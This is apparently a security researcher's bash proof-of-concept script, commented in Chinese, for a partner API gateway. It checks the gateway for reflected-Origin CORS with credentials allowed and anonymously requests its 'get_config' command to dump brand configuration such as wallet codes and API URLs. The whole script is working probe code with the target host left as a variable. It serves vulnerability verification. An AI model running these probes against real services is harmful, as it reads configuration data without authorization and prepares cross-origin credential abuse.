#!/usr/bin/env bash
# VirtualSoft Lobby 网关 CORS 反射 + 匿名 get_config 判定（一次跑完三条判据）
# 用法: HOST=admincert.<vendor>.tech CTRL=partnerapi.<brand>.com ./vsoft_admincert_lobby_cors.sh
set -u
HOST="${HOST:?set HOST, e.g. admincert.example.tech}"
CTRL="${CTRL:-}"          # 对照组品牌网关 host，可选
API="https://$HOST/api/api/partner_api/Lobby/Api"
EVIL="${EVIL:-https://artx-cors-probe.example}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
OUT="${OUT:-./lobby_cors}"; mkdir -p "$OUT"
RID() { printf '%d' $(( (RANDOM*RANDOM) % 9000000000000 + 1000000000000 )); }

echo '=== 1) OPTIONS 预检：任意 Origin 是否被反射并带 ACAC ==='
curl -sS -D "$OUT/hdr_opt.txt" -o /dev/null -X OPTIONS "$API" \
  -H "Host: $HOST" -H "Origin: $EVIL" \
  -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: content-type,x-token' \
  -H "User-Agent: $UA"
grep -iE 'access-control-|HTTP/' "$OUT/hdr_opt.txt"
grep -qi 'access-control-allow-origin:.*artx' "$OUT/hdr_opt.txt" \
  && echo '[!] ACAO 反射成立' || echo '[=] 未见 ACAO 反射（换路径/换出口复核）'
grep -qi 'access-control-allow-credentials: *true' "$OUT/hdr_opt.txt" \
  && echo '[!] ACAC:true —— 可跨源带凭据' || echo '[=] 无 ACAC'

sleep 2
echo '=== 2) 匿名 POST get_config（零 Cookie / 零 token） ==='
R=$(RID)
curl -sS -D "$OUT/hdr_cfg.txt" -o "$OUT/cfg.bin" -X POST "$API" \
  -H "Host: $HOST" -H 'Content-Type: application/json' -H "Origin: $EVIL" -H "User-Agent: $UA" \
  --data "{\"command\":\"get_config\",\"params\":{},\"rid\":\"$R\",\"wid\":\"\"}"
grep -iE 'HTTP/|content-length|access-control-allow-origin' "$OUT/hdr_cfg.txt"
echo "bytes=$(wc -c < "$OUT/cfg.bin")  head5=$(head -c 5 "$OUT/cfg.bin")"
python3 - "$OUT/cfg.bin" "$R" <<'PY'
import json,sys
raw=open(sys.argv[1],'rb').read()
rid=sys.argv[2]
try:
    j=json.loads(raw[5:].decode('utf-8','ignore') if raw[:5]==b'ENTRO' else raw.decode('utf-8','ignore'))
except Exception as e:
    print('[-] 非 JSON:',e,raw[:80]); sys.exit()
d=j.get('data',{})
print('code =',j.get('code'),' rid =',j.get('rid'),'(回显' + ('一致' if j.get('rid')==rid else '不一致') + ')')
for k in ('partner','walletcode','urlApi','urlProducts','cmsApi','geoApi','recaptcha'):
    v=d.get(k)
    if isinstance(v,str) and 'api_key=' in v:
        import re; v=re.sub(r'api_key=[^&]+','api_key=<REDACTED>',v)
    print(f'{k:14s}=',str(v)[:180])
PY

sleep 2
echo '=== 3) 证伪对照：非兜底 / 非通用匿名读通道 ==='
for c in get_countries artx_no_such_cmd_1; do
  printf '[%s] ' "$c"
  curl -sS -o "$OUT/$c.bin" -w '%{http_code} %{size_download}B\n' -X POST "$API" \
    -H 'Content-Type: application/json' -H "User-Agent: $UA" \
    --data "{\"command\":\"$c\",\"params\":{},\"rid\":\"$(RID)\",\"wid\":\"\"}"
  head -c 80 "$OUT/$c.bin"; echo
  sleep 2
done

if [ -n "$CTRL" ]; then
  echo "=== 4) 对照组 $CTRL/Lobby/Api 是否同样反射（预期：无 ACAO/ACAC） ==="
  curl -sS -D - -o /dev/null -X OPTIONS "https://$CTRL/Lobby/Api" \
    -H "Origin: $EVIL" -H "User-Agent: $UA" | grep -iE 'HTTP/|access-control-'
fi

# 判据速记
#   ACAO == 我方 Origin 且 ACAC:true              -> CORS 源校验缺失
#   allow-headers 含 x-token / swarm-session      -> 认证头被显式放行
#   get_config 十万字节级 + rid 回显 + data.urlApi -> 匿名读取整份品牌配置（常为 dev 环境）
#   未知命令回 {"code":20000,"result":0}          -> 证明上一条不是统一模板
#   对照组无 ACAO                                 -> 反射属该前置层独立配置